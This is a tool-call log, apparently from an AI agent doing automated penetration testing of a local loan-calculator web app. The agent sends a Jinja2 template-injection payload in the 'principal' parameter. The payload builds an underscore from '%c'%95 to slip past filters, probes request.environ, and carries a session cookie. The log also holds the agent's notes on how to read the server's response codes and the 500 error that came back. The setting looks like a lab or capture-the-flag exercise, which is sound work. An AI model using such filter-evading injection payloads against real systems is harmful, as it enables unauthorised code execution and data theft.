# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-15
- **Identifier**: environ_via_set
- **Call ID**: 3JDSt4mLCsNFXtRVTO3wrDPF91H

## Parameters

Parameter generation took **24.64s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "environ_via_set",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%set u='%c'%95%}{%set e=request%(u+'environ')%}{%print(7*7)%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "redirect-times": 0,
    "timeout": 10,
    "show-request": "no",
    "keyword": "loan_principal"
  },
  "call_expectations": "~5s; if 200 output=49 the %mod on request silently returned; if 500 the expression errored (Request has no __mod__); if 400 the set variable made output non-numeric"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: loan_principal
method: GET
query-params: principal={%set u='%c'%95%}{%set e=request%(u+'environ')%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (410 bytes):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25set+e%3Drequest%25%28u%2B%27environ%27%29%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 195ns, connect: 249.774µs, server: 14.752648ms, total: 15.588862ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-3199905384.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 06:26:31 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

[info] searching keyword pattern: loan_principal
``````````

## STDERR

(empty)
